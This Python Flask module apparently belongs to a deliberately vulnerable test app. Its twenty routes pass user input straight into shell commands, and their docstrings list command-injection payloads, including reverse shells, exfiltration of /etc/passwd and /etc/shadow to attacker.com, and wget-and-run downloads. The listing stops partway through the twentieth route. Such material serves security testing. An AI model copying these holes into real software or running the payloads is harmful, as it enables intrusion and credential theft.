"""
Command Injection Vulnerabilities Module
Contains 20 distinct Command Injection vulnerabilities with 20 test cases each.
Total: 400 Command Injection test cases.
"""

from flask import Blueprint, request, jsonify, render_template_string
import subprocess
import os
import socket
import re

cmdi_bp = Blueprint('cmdi', __name__, url_prefix='/vuln/cmdi')

# ============================================================================
# VULNERABILITY 1: Basic System Command Execution (Ping)
# ============================================================================
@cmdi_bp.route('/ping', methods=['GET', 'POST'])
def cmdi_ping():
    """
    Vulnerability: Direct command execution with user input in ping command
    Test Cases (20):
    1. host=127.0.0.1; whoami
    2. host=127.0.0.1 && cat /etc/passwd
    3. host=127.0.0.1 | ls -la
    4. host=`whoami`
    5. host=$(cat /etc/shadow)
    6. host=127.0.0.1%0Aid
    7. host=127.0.0.1%0D%0Auname -a
    8. host=127.0.0.1$(touch /tmp/pwned)
    9. host=127.0.0.1; curl http://attacker.com/$(whoami)
    10. host=127.0.0.1 || nc -e /bin/sh attacker.com 4444
    11. host=127.0.0.1; python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
    12. host=${IFS}cat${IFS}/etc/passwd
    13. host=127.0.0.1;{cat,/etc/passwd}
    14. host=127.0.0.1; echo ZWNobyBwb3duZWQ= | base64 -d | sh
    15. host=127.0.0.1; printf '%s\n' 'pwned' > /tmp/test
    16. host=127.0.0.1; find / -perm -4000 2>/dev/null
    17. host=127.0.0.1; grep -r "password" /etc/
    18. host=127.0.0.1; tar czf /tmp/data.tar.gz /home
    19. host=127.0.0.1; ssh -o StrictHostKeyChecking=no user@attacker.com
    20. host=127.0.0.1; wget http://attacker.com/shell.sh -O /tmp/s.sh && bash /tmp/s.sh
    """
    host = request.args.get('host', '127.0.0.1') or request.form.get('host', '127.0.0.1')
    try:
        result = subprocess.check_output(f"ping -c 2 {host}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>{{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 2: Directory Listing with User Input
# ============================================================================
@cmdi_bp.route('/listdir', methods=['GET', 'POST'])
def cmdi_listdir():
    """
    Vulnerability: Command injection in directory listing
    Test Cases (20):
    1. dir=/var; cat /etc/passwd
    2. dir=/tmp && rm -rf /var/log
    3. dir=/home | nc attacker.com 4444 < /etc/shadow
    4. dir=$(ls -la /root)
    5. dir=`find / -name "*.conf"`
    6. dir=/var%0Aid
    7. dir=/tmp%0D%0Acat /proc/version
    8. dir=/var$(whoami)
    9. dir=/tmp; curl -X POST -d @/etc/passwd http://attacker.com/collect
    10. dir=/var || bash -i >& /dev/tcp/attacker.com/4444 0>&1
    11. dir=/tmp; perl -e 'use Socket;$i="attacker.com";$p=4444;socket(S,PF_INET,SOCK_STREAM,connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i")'
    12. dir=${IFS}/bin${IFS}/bash
    13. dir=/var;{nc,attacker.com,4444} </etc/passwd
    14. dir=/tmp; echo 'cGFzc3dvcmQ=' | base64 -d
    15. dir=/var; touch /tmp/dir_pwned_$(date +%s)
    16. dir=/tmp; find . -type f -exec cat {} \;
    17. dir=/var; awk '{print}' /etc/hosts
    18. dir=/tmp; zip -r exfil.zip /etc
    19. dir=/var; rsync -avz /etc attacker.com:/backup
    20. dir=/tmp; ftp -n attacker.com <<EOF
    """
    directory = request.args.get('dir', '/tmp') or request.form.get('dir', '/tmp')
    try:
        result = subprocess.check_output(f"ls -la {directory}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>{{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 3: File Conversion with User-Specified Path
# ============================================================================
@cmdi_bp.route('/convert', methods=['GET', 'POST'])
def cmdi_convert():
    """
    Vulnerability: Command injection in file conversion utility
    Test Cases (20):
    1. file=test.txt; id
    2. file=input.pdf && cat /etc/shadow
    3. file=doc.docx | nc -lvp 4444
    4. file=$(cat /proc/self/environ)
    5. file=`env`
    6. file=data.csv%0Aps aux
    7. file=image.jpg%0D%0Anetstat -tulpn
    8. file=report.pdf$(hostname)
    9. file=test; curl http://attacker.com/?data=$(cat /etc/passwd | base64)
    10. file=input || python3 -c "import pty;pty.spawn('/bin/bash')"
    11. file=test; ruby -rsocket -e'f=TCPSocket.open("attacker.com",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
    12. file=${HOME}/.ssh/id_rsa
    13. file=data;{sh,0<&2}&{cat,/etc/passwd}
    14. file=test; seq 1 10 | xargs -I{} echo {}
    15. file=input; ln -s /etc/passwd /tmp/link_$$
    16. file=data; head -100 /var/log/auth.log
    17. file=test; tail -f /var/log/syslog &
    18. file=input; md5sum /etc/shadow
    19. file=test; sha256sum /root/.bash_history
    20. file=data; openssl enc -aes-256-cbc -in /etc/passwd -out /tmp/enc.dat -k secret
    """
    filename = request.args.get('file', 'test.txt') or request.form.get('file', 'test.txt')
    output_format = request.args.get('format', 'pdf') or request.form.get('format', 'pdf')
    try:
        result = subprocess.check_output(f"file {filename} && echo 'Converting to {output_format}'", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>{{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 4: Network Diagnostic Tool (Traceroute)
# ============================================================================
@cmdi_bp.route('/traceroute', methods=['GET', 'POST'])
def cmdi_traceroute():
    """
    Vulnerability: Command injection in traceroute diagnostic
    Test Cases (20):
    1. target=google.com; whoami
    2. target=192.168.1.1 && w
    3. target=localhost | last -n 100
    4. target=$(users)
    5. target=`uptime`
    6. target=example.com%0Agroups
    7. target=test.local%0D%0Aid
    8. target=10.0.0.1$(cat /etc/issue)
    9. target=google.com; nslookup attacker.com
    10. target=local || dig ANY attacker.com
    11. target=test; host -t MX attacker.com
    12. target=${IFS}example.com
    13. target=192.168.1.1;{echo,pwned}
    14. target=google.com; whois attacker.com
    15. target=local; arp -a
    16. target=test; route -n
    17. target=192.168.1.1; iptables -L
    18. target=google.com; ss -tulpn
    19. target=local; lsof -i :80
    20. target=test; tcpdump -i any -c 10 port 80
    """
    target = request.args.get('target', 'google.com') or request.form.get('target', 'google.com')
    try:
        result = subprocess.check_output(f"traceroute -m 2 {target}", shell=True, stderr=subprocess.STDOUT, timeout=10)
        return render_template_string("<pre>{{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 5: Backup Creation with Archive Name
# ============================================================================
@cmdi_bp.route('/backup', methods=['GET', 'POST'])
def cmdi_backup():
    """
    Vulnerability: Command injection in backup archive creation
    Test Cases (20):
    1. name=backup; id
    2. name=db_dump && tar -czf /tmp/pwned.tar.gz /etc
    3. name=files | gzip -d /etc/shadow
    4. name=$(ls /root)
    5. name=`cat /proc/cpuinfo`
    6. name=archive%0Amount
    7. name=backup%0D%0Adf -h
    8. name=data$(free -m)
    9. name=test; curl -T /etc/passwd ftp://attacker.com/
    10. name=backup || scp /etc/shadow user@attacker.com:/loot
    11. name=files; sftp user@attacker.com <<< $'put /etc/passwd\nbye'
    12. name=${BACKUP_DIR}/exfil
    13. name=archive;{dd,if=/dev/sda,of=/tmp/disk.img}
    14. name=backup; gpg --symmetric /etc/shadow
    15. name=test; split -b 1M /var/log/syslog /tmp/part_
    16. name=data; bunzip2 /tmp/compressed.bz2
    17. name=backup; unxz /tmp/archive.xz
    18. name=files; lzma -d /tmp/file.lzma
    19. name=test; zstd /etc/passwd -o /tmp/compressed.zst
    20. name=backup; 7z a /tmp/everything.7z /home /etc /var
    """
    backup_name = request.args.get('name', 'backup') or request.form.get('name', 'backup')
    source_path = request.args.get('path', '/var/www') or request.form.get('path', '/var/www')
    try:
        result = subprocess.check_output(f"tar -czf /tmp/{backup_name}.tar.gz {source_path}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Backup created: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 6: Log Viewer with Pattern Matching
# ============================================================================
@cmdi_bp.route('/viewlogs', methods=['GET', 'POST'])
def cmdi_viewlogs():
    """
    Vulnerability: Command injection in log viewing utility
    Test Cases (20):
    1. pattern=error; id
    2. pattern=warning && cat /etc/passwd
    3. pattern=critical | nc attacker.com 4444
    4. pattern=$(grep -r password /etc/)
    5. pattern=`find /var/log -name "*.log"`
    6. pattern=failed%0Alastb
    7. pattern=success%0D%0Aauth.log
    8. pattern=login$(cat /etc/hosts)
    9. pattern=test; journalctl -u ssh
    10. pattern=error || dmesg | tail -100
    11. pattern=warning; syslog-ng-ctl stats
    12. pattern=${LOG_PATTERN}
    13. pattern=critical;{cat,/var/log/auth.log}
    14. pattern=failed; fail2ban-client status
    15. pattern=test; ausearch -m USER_LOGIN
    16. pattern=error; aureport --login
    17. pattern=warning; sealert -l '*'
    18. pattern=critical; apparmor_status
    19. pattern=test; selinuxenabled && echo "SELinux enabled"
    20. pattern=error; osqueryi "SELECT * FROM processes"
    """
    pattern = request.args.get('pattern', 'error') or request.form.get('pattern', 'error')
    logfile = request.args.get('file', '/var/log/syslog') or request.form.get('file', '/var/log/syslog')
    try:
        result = subprocess.check_output(f"grep '{pattern}' {logfile}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>{{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 7: Image Processing with Dimensions
# ============================================================================
@cmdi_bp.route('/resize', methods=['GET', 'POST'])
def cmdi_resize():
    """
    Vulnerability: Command injection in image resizing
    Test Cases (20):
    1. width=100; id
    2. height=200 && convert /etc/passwd.png /tmp/out.png
    3. size=300x400 | identify /etc/shadow
    4. width=$(mogrify -format jpg /etc/*.png)
    5. height=`display -window root`
    6. dims=800x600%0Astream -size 800x600 rgb:-
    7. size=1024x768%0D%0Acompare img1.png img2.png
    8. width=500$(animate *.gif)
    9. size=test; curl -F "file=@/etc/passwd" http://attacker.com/upload
    10. height=auto || montage -label "%f" *.jpg gallery.png
    11. width=100; composite overlay.png base.png result.png
    12. height=${IMAGE_HEIGHT}
    13. size=full;{import,-window,root,screenshot.png}
    14. width=orig; convert input.png -blur 0x5 output.png
    15. height=fit; convert input.png -rotate 90 output.png
    16. size=thumb; convert input.png -thumbnail 100x100 output.png
    17. width=max; convert input.png -scale 50% output.png
    18. height=min; convert input.png -crop 100x100+0+0 output.png
    19. size=cover; convert input.png -gravity center -extent 800x600 output.png
    20. width=fill; convert input.png \( -clone 0 -blur 0x10 \) +swap -compose dissolve -define compose:args=30 -composite out.png
    """
    width = request.args.get('width', '800') or request.form.get('width', '800')
    height = request.args.get('height', '600') or request.form.get('height', '600')
    image_file = request.args.get('file', 'input.png') or request.form.get('file', 'input.png')
    try:
        result = subprocess.check_output(f"identify -format '%w x %h' {image_file}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Image info: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 8: Email Notification System
# ============================================================================
@cmdi_bp.route('/sendmail', methods=['GET', 'POST'])
def cmdi_sendmail():
    """
    Vulnerability: Command injection in email sending utility
    Test Cases (20):
    1. recipient=user@test.com; id
    2. to=admin@example.com && cat /etc/passwd | mail attacker.com
    3. email=test@mail.com | echo "pwned" | mail -s "Test" attacker.com
    4. recipient=$(cat /etc/aliases)
    5. to=`postconf -n`
    6. addr=user@domain.com%0Amailq
    7. email=test@example.org%0D%0Apostqueue -p
    8. recipient=admin$(postsuper -r ALL)
    9. to=test; sendmail -bv attacker.com
    10. email=user || msmtp -a attacker.com test@example.com
    11. recipient=test; mpack -s "Data" /etc/passwd attacker.com
    12. to=${MAIL_RECIPIENT}
    13. email=admin;{mutt,-s,"Report",attacker.com} </etc/shadow
    14. recipient=user; alpine -attach /etc/passwd -subject "File" attacker.com
    15. to=test; pine -attach /etc/shadow attacker.com
    16. email=admin; claws-mail --attach /etc/passwd --to attacker.com
    17. recipient=user; thunderbird -compose "to=attacker.com,attachment=file:///etc/passwd"
    18. to=test; evolution --compose --to attacker.com --attach /etc/passwd
    19. email=admin; kmail --msgtype mail --to attacker.com --attach /etc/passwd
    20. recipient=user; geary --help
    """
    recipient = request.args.get('recipient', 'user@example.com') or request.form.get('recipient', 'user@example.com')
    subject = request.args.get('subject', 'Notification') or request.form.get('subject', 'Notification')
    body = request.args.get('body', 'Hello') or request.form.get('body', 'Hello')
    try:
        result = subprocess.check_output(f"echo '{body}' | mail -s '{subject}' {recipient}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Email sent: {{ result }}</pre>", result=result.decode() if result else "Success")
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 9: Database Dump Utility
# ============================================================================
@cmdi_bp.route('/dbdump', methods=['GET', 'POST'])
def cmdi_dbdump():
    """
    Vulnerability: Command injection in database dump
    Test Cases (20):
    1. dbname=mydb; id
    2. database=testdb && mysqldump -u root testdb | nc attacker.com 4444
    3. db=production | pg_dump template1
    4. dbname=$(mysql -e "SHOW DATABASES")
    5. database=`psql -l`
    6. db=schema%0Amongo --eval "db.adminCommand('listDatabases')"
    7. dbname=app%0D%0Arethinkdb --info
    8. database=main$(redis-cli INFO)
    9. db=test; mongodump --out /tmp/dump
    10. database=prod || couchdb-dump http://localhost:5984
    11. db=mydb; sqlite3 /var/db/app.db ".dump"
    12. database=${DB_NAME}
    13. db=oracle;{expdp,userid=/,directory=DATA_PUMP_DIR,dumpfile=export.dmp}
    14. dbname=cassandra; nodetool snapshot
    15. database=influx; influxd backup /tmp/backup
    16. db=elastic; curl -X GET "localhost:9200/_snapshot"
    17. database=mongo; mongorestore --drop /tmp/dump
    18. db=postgres; psql -c "COPY users TO '/tmp/users.csv' CSV"
    19. database=mysql; mysql -e "SELECT * INTO OUTFILE '/tmp/data.txt'"
    20. dbname=test; mariadb-dump --all-databases
    """
    dbname = request.args.get('dbname', 'mydb') or request.form.get('dbname', 'mydb')
    try:
        result = subprocess.check_output(f"mysqldump {dbname} 2>&1 | head -20", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Database dump (first 20 lines): {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 10: Git Repository Operations
# ============================================================================
@cmdi_bp.route('/gitops', methods=['GET', 'POST'])
def cmdi_gitops():
    """
    Vulnerability: Command injection in git operations
    Test Cases (20):
    1. repo=myrepo; id
    2. repository=project && git clone https://github.com/attacker/malicious.git
    3. repo=code | git push origin master --force
    4. repository=$(git remote -v)
    5. repo=`git log --oneline`
    6. name=feature%0Agit stash list
    7. branch=develop%0D%0Agit branch -a
    8. repo=main$(git tag -l)
    9. repository=test; git fetch --all
    10. repo=master || git pull --rebase
    11. repository=dev; git merge origin/dev
    12. name=${GIT_REPO}
    13. repo=src;{git,checkout,--orphan,newbranch}
    14. repository=app; git reset --hard HEAD~1
    15. repo=web; git cherry-pick abc123
    16. branch=feat; git rebase -i HEAD~5
    17. repo=api; git bisect start
    18. repository=lib; git filter-branch --force
    19. repo=core; git gc --aggressive
    20. branch=main; git fsck --full
    """
    repo_name = request.args.get('repo', 'myrepo') or request.form.get('repo', 'myrepo')
    action = request.args.get('action', 'status') or request.form.get('action', 'status')
    try:
        result = subprocess.check_output(f"git -C /tmp/{repo_name} {action} 2>&1", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Git output: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 11: Package Installation
# ============================================================================
@cmdi_bp.route('/install', methods=['GET', 'POST'])
def cmdi_install():
    """
    Vulnerability: Command injection in package installation
    Test Cases (20):
    1. package=npm; id
    2. pkg=express && npm install express && cat /etc/passwd
    3. package=pip | pip install requests
    4. pkg=$(apt list --installed)
    5. package=`yum list installed`
    6. name=flask%0Adpkg -l
    7. pkg=django%0D%0Arpm -qa
    8. package=lodash$(pacman -Q)
    9. pkg=test; gem install rails
   10. package=axios || cargo install serde
   11. pkg=react; go get github.com/gorilla/mux
   12. name=${PKG_MANAGER}
   13. package=vue;{composer,require,vue}
   14. pkg=angular; nuget install angular
   15. package=svelte; bower install svelte
   16. name=ember; meteor add ember
   17. pkg=backbone; spm install backbone
   18. package=jquery; volo add jquery
   19. name=underscore; duo install underscore
   20. pkg=moment; jspm install moment
    """
    package = request.args.get('package', 'flask') or request.form.get('package', 'flask')
    try:
        result = subprocess.check_output(f"pip install {package} --dry-run 2>&1", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Package install preview: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 12: Certificate Generation
# ============================================================================
@cmdi_bp.route('/certgen', methods=['GET', 'POST'])
def cmdi_certgen():
    """
    Vulnerability: Command injection in SSL certificate generation
    Test Cases (20):
    1. domain=example.com; id
    2. cn=test.org && openssl req -new -keyout key.pem -out cert.pem
    3. domain=mysite.net | openssl x509 -in cert.pem -text
    4. cn=$(openssl version)
    5. domain=`openssl ciphers`
    6. name=secure.com%0Aopenssl rand -base64 32
    7. cn=api.example.org%0D%0Aopenssl dgst -sha256 file.txt
    8. domain=shop$(openssl enc -aes-256-cbc -salt -in data -out data.enc)
    9. cn=test; openssl pkcs12 -export -out cert.pfx
    10. domain=site || openssl s_client -connect attacker.com:443
   11. cn=portal; openssl verify -CAfile ca.pem cert.pem
   12. name=${SSL_DOMAIN}
   13. domain=app;{openssl,req,-x509,-newkey,rsa:4096}
   14. cn=web; openssl genrsa -out private.key 2048
   15. domain=api; openssl rsa -in key.pem -pubout
   16. name=ssl; openssl dhparam -out dhparam.pem 2048
   17. cn=cert; openssl crl2pkcs7 -nocrl -certfile cert.pem
   18. domain=ca; openssl pkcs7 -print_certs -in bundle.p7b
   19. cn=ocsp; openssl ocsp -issuer ca.pem -cert cert.pem
   20. domain=crl; openssl ca -gencrl -out crl.pem
    """
    domain = request.args.get('domain', 'example.com') or request.form.get('domain', 'example.com')
    try:
        result = subprocess.check_output(f"openssl req -new -newkey rsa:2048 -nodes -keyout /tmp/{domain}.key -out /tmp/{domain}.csr -subj '/CN={domain}' 2>&1", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Certificate generated: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 13: Container Management
# ============================================================================
@cmdi_bp.route('/container', methods=['GET', 'POST'])
def cmdi_container():
    """
    Vulnerability: Command injection in container operations
    Test Cases (20):
    1. container=myapp; id
    2. name=webapp && docker ps && cat /etc/shadow
    3. container=nginx | docker images
    4. name=$(docker volume ls)
    5. container=`docker network ls`
    6. image=ubuntu%0Adocker stats
    7. name=redis%0D%0Adocker top
    8. container=postgres$(docker inspect web)
    9. image=test; docker logs app
   10. name=api || docker exec -it web /bin/bash
   11. container=db; docker cp /etc/passwd web:/tmp/
   12. image=${DOCKER_IMAGE}
   13. name=cache;{docker,run,-d,redis}
   14. container=worker; docker stop $(docker ps -q)
   15. name=frontend; docker rm -f $(docker ps -aq)
   16. image=backend; docker rmi $(docker images -q)
   17. container=proxy; docker build -t myapp .
   18. name=service; docker-compose up -d
   19. container=job; docker swarm init
   20. image=task; kubectl get pods
    """
    container_name = request.args.get('container', 'myapp') or request.form.get('container', 'myapp')
    action = request.args.get('action', 'ps') or request.form.get('action', 'ps')
    try:
        result = subprocess.check_output(f"docker {action} {container_name} 2>&1", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Docker output: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 14: Cron Job Scheduler
# ============================================================================
@cmdi_bp.route('/scheduler', methods=['GET', 'POST'])
def cmdi_scheduler():
    """
    Vulnerability: Command injection in cron job scheduling
    Test Cases (20):
    1. command=backup.sh; id
    2. task="0 * * * *" && cat /etc/crontab
    3. schedule="*/5 * * * *" | crontab -l
    4. job=$(cat /var/spool/cron/*)
    5. cmd=`systemctl list-timers`
    6. expr=hourly%0Asystemctl status cron
    7. timing=daily%0D%0Asystemctl list-units
    8. schedule=weekly$(atq)
    9. task=test; at now + 1 hour
   10. job=cleanup || batch <<EOF
   11. schedule=midnight; systemd-run --on-calendar="daily" /usr/bin/backup
   12. expr=${CRON_EXPR}
   13. task=report;{anacron,-t,/etc/anacrontab}
   14. cmd=sync; timerfd-create
   15. schedule=boot; inotifywait -m /tmp
   16. timing=now; incron --edit
   17. expr=reboot; run-parts /etc/cron.daily
   18. task=hourly; fcron -l
   19. job=daily; ccron -l
   20. schedule=weekly; vixie-cron
    """
    command = request.args.get('command', 'backup.sh') or request.form.get('command', 'backup.sh')
    schedule = request.args.get('schedule', '0 * * * *') or request.form.get('schedule', '0 * * * *')
    try:
        result = subprocess.check_output(f"echo '{schedule} {command}' | crontab - 2>&1", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Cron scheduled: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 15: DNS Lookup Utility
# ============================================================================
@cmdi_bp.route('/dnslookup', methods=['GET', 'POST'])
def cmdi_dnslookup():
    """
    Vulnerability: Command injection in DNS lookup
    Test Cases (20):
    1. hostname=google.com; id
    2. domain=example.org && host -a google.com
    3. query=mysite.net | nslookup attacker.com
    4. hostname=$(dig ANY example.com)
    5. domain=`nslookup google.com`
    6. name=test.local%0Adig MX gmail.com
    7. query=api.server.com%0D%0Ahost -t NS cloudflare.com
    8. hostname=www$(dig +short github.com)
    9. domain=test; dig @8.8.8.8 attacker.com
   10. query=mail || nslookup -type=MX gmail.com
   11. hostname=cdn; host -t CNAME cdn.cloudflare.com
   12. name=${DNS_QUERY}
   13. domain=internal;{dig,-x,192.168.1.1}
   14. query=ptr; dig -x 8.8.8.8
   15. hostname=mx; nslookup -sil -po=53 _dmarc.gmail.com
   16. name=txt; dig TXT _spf.google.com
   17. domain=caa; dig CAA letsencrypt.org
   18. query=ds; dig DS example.com
   19. hostname=dnskey; dig DNSKEY example.com
   20. name=rrsig; dig RRSIG example.com
    """
    hostname = request.args.get('hostname', 'google.com') or request.form.get('hostname', 'google.com')
    try:
        result = subprocess.check_output(f"host {hostname}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>DNS Lookup: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 16: WHOIS Information
# ============================================================================
@cmdi_bp.route('/whois', methods=['GET', 'POST'])
def cmdi_whois():
    """
    Vulnerability: Command injection in WHOIS lookup
    Test Cases (20):
    1. domain=example.com; id
    2. query=google.org && whois attacker.com
    3. lookup=mysite.net | whois -h whois.server.com
    4. domain=$(whois -H example.com)
    5. query=`whois -i 8.8.8.8`
    6. name=registered.com%0Awhois -a apple.com
   7. lookup=tld%0D%0Awhois -r ARIN
   8. domain=org$(whois --help)
   9. query=test; whois -c US example.com
   10. lookup=info || whois -m MICHAEL-123
   11. domain=com; whois -n nameserver.example.com
   12. name=${WHOIS_DOMAIN}
   13. query=net;{whois,-p,43,example.com}
   14. lookup=edu; whois -P 43 example.com
   15. domain=gov; whois -R RIPE example.com
   16. name=mil; whois -S example.com
   17. query=int; whois -V example.com
   18. lookup=arpa; whois -W timeout=10 example.com
   19. domain=io; whois -Y example.com
   20. name=ai; whois -Z example.com
    """
    domain = request.args.get('domain', 'example.com') or request.form.get('domain', 'example.com')
    try:
        result = subprocess.check_output(f"whois {domain} 2>&1 | head -50", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>WHOIS Info: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 17: System Resource Monitor
# ============================================================================
@cmdi_bp.route('/monitor', methods=['GET', 'POST'])
def cmdi_monitor():
    """
    Vulnerability: Command injection in system monitoring
    Test Cases (20):
    1. resource=cpu; id
    2. metric=memory && free -h && cat /etc/passwd
    3. monitor=disk | df -h
    4. resource=$(vmstat 1 5)
    5. metric=`iostat -x 1`
    6. watch=network%0Asar -n DEV 1 3
    7. monitor=process%0D%0Atop -bn1
    8. resource=load$(uptime)
    9. metric=test; mpstat 1 3
   10. monitor=io || iotop -boqqq
   11. resource=swap; swapon --show
   12. watch=${MONITOR_RESOURCE}
   13. metric=pid;{ps,aux,--sort=-%mem}
   14. monitor=thread; pstree -p
   15. resource=fd; lsof | head -50
   16. name=socket; ss -s
   17. metric=irq; cat /proc/interrupts
   18. monitor=context; vmstat -s
   19. resource=pressure; cat /proc/pressure/cpu
   20. watch=cgroup; systemd-cgtop
    """
    resource = request.args.get('resource', 'cpu') or request.form.get('resource', 'cpu')
    try:
        if resource == 'cpu':
            result = subprocess.check_output("top -bn1 | head -20", shell=True, stderr=subprocess.STDOUT)
        elif resource == 'memory':
            result = subprocess.check_output("free -h", shell=True, stderr=subprocess.STDOUT)
        elif resource == 'disk':
            result = subprocess.check_output("df -h", shell=True, stderr=subprocess.STDOUT)
        else:
            result = subprocess.check_output(f"{resource}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>System Monitor: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 18: Text Search and Replace
# ============================================================================
@cmdi_bp.route('/searchreplace', methods=['GET', 'POST'])
def cmdi_searchreplace():
    """
    Vulnerability: Command injection in text search/replace
    Test Cases (20):
    1. search=error; id
    2. find=old && grep -r "old" /etc/
    3. pattern=test | sed 's/old/new/g'
    4. search=$(awk '{print}' /etc/passwd)
    5. find=`cut -d: -f1 /etc/passwd`
    6. regex=^[a-z]%0Atr 'a-z' 'A-Z' < /etc/hosts
    7. pattern=\.com$%0D%0Agrep -E "\.org$" /etc/hosts
    8. search=admin$(wc -l /var/log/*)
    9. find=test; sort /etc/passwd
   10. pattern=foo || uniq -c /var/log/syslog
   11. search=bar; paste file1 file2
   12. regex=${SEARCH_PATTERN}
   13. find=baz;{join,file1,file2}
   14. pattern=qux; comm file1 file2
   15. search=abc; diff file1 file2
   16. name=xyz; patch < fix.patch
   17. find=num; fold -w 80 longfile.txt
   18. pattern=space; fmt -w 60 document.txt
   19. search=tab; expand -t 4 file.txt
   20. regex=newline; unexpand -t 4 file.txt
    """
    search_term = request.args.get('search', 'error') or request.form.get('search', 'error')
    file_path = request.args.get('file', '/var/log/syslog') or request.form.get('file', '/var/log/syslog')
    try:
        result = subprocess.check_output(f"grep '{search_term}' {file_path}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Search results: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 19: File Permission Changer
# ============================================================================
@cmdi_bp.route('/chmod', methods=['GET', 'POST'])
def cmdi_chmod():
    """
    Vulnerability: Command injection in permission modification
    Test Cases (20):
    1. mode=755; id
    2. perms=644 && chmod 644 /etc/passwd
    3. permission=o+rwx | chown root:root /tmp/file
    4. mode=$(stat -c '%a' /etc/shadow)
    5. perms=`ls -la /root`
    6. access=777%0Achgrp root /tmp/file
    7. mode=u+s%0D%0Asetfacl -m u::rwx /tmp/file
    8. permission=g+s$(getfacl /etc/passwd)
    9. mode=test; chattr +i /tmp/file
   10. perms=secure || lsattr /tmp/file
   11. mode=private; capsh --print
   12. access=${FILE_MODE}
   13. perms=public;{setcap,cap_net_bind_service=+ep,/usr/bin/python}
   14. mode=restricted; getcap /usr/bin/python
   15. permission=default; umask 022
   16. access=custom; aclget /tmp/file
   17. mode=acl; aclput /tmp/file
   18. perms=xattr; setfattr -n user.test -v value /tmp/file
   19. mode=attr; getfattr -d /tmp/file
   20. access=selinux; chcon -t tmp_t /tmp/file
    """
    mode = request.args.get('mode', '644') or request.form.get('mode', '644')
    filepath = request.args.get('file', '/tmp/testfile') or request.form.get('file', '/tmp/testfile')
    try:
        result = subprocess.check_output(f"chmod {mode} {filepath} && ls -la {filepath}", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Permissions changed: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))

# ============================================================================
# VULNERABILITY 20: Process Manager
# ============================================================================
@cmdi_bp.route('/process', methods=['GET', 'POST'])
def cmdi_process():
    """
    Vulnerability: Command injection in process management
    Test Cases (20):
    1. pid=1; id
    2. process=bash && kill -9 1234
    3. name=python | pkill -f malicious
    4. pid=$(pgrep sshd)
    5. process=`pidof nginx`
    6. service=apache%0Aservice --status-all
    7. name=mysql%0D%0Asystemctl status mysql
    8. pid=80$(service apache2 restart)
    9. process=test; systemctl start nginx
